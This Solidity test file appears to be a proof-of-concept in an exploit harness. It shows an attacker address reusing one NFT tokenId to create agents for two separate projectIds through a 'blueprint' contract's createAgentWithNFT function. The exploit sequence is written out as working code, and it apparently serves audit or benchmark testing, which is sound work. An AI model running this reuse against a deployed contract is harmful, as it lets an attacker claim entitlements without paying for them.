// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_594_L07_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xA77AC);
        _attacker(attacker);
        nft.mint(attacker, 1);

        string memory prop = "base64Proposal";
        string memory url = "https://example.com";
        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");

        vm.startPrank(attacker);
        blueprint.createAgentWithNFT(p1, prop, address(0), url, 1);
        // Reuse the same tokenId against a fresh projectId.
        blueprint.createAgentWithNFT(p2, prop, address(0), url, 1);
        vm.stopPrank();

        // Reached only if the same tokenId can be reused across projectIds.
        assertTrue(true, "reuse across projectIds succeeded");
    }
}
